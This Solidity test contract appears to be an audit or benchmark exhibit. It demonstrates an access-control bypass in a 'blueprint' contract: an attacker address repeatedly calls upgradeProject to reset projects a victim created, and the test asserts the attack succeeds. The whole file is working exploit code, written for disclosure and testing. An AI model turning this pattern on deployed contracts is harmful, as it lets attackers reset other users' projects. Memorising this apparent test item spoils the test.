// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";

contract Exploit_219_L03_r1 is ExhibitHarness {
    address internal constant VICTIM = address(0xB0B);
    address internal constant ATTACKER = address(0xBAD);

    function _createProject(bytes32 pid) private {
        vm.prank(VICTIM);
        blueprint.createProjectIDAndProposalRequest(pid, "base64RecParam", "https://server.example");
    }

    function _attackUpgrade(bytes32 pid, string memory label) private {
        bytes memory data = abi.encodeWithSignature("upgradeProject(bytes32)", pid);
        bool ok = _bypass(label, address(blueprint), data);
        assertTrue(ok, "upgradeProject access-control bypass failed");
    }

    function exploit() internal override {
        _victim(VICTIM);
        _attacker(ATTACKER);
        _protocol(address(blueprint));
        _measureToken(address(mockToken));
        _impact("token_decimals", 18);

        bytes32 projectId2 = keccak256("second-active-project");

        _createProject(projectId);
        _createProject(projectId2);

        // Unauthorized attacker resets multiple active projects.
        _attackUpgrade(projectId, "attackerUpgradeProject1");
        _attackUpgrade(projectId2, "attackerUpgradeProject2");

        // Repeated reset on the same project is also permitted.
        _attackUpgrade(projectId, "attackerRepeatedUpgradeProject1");
    }
}
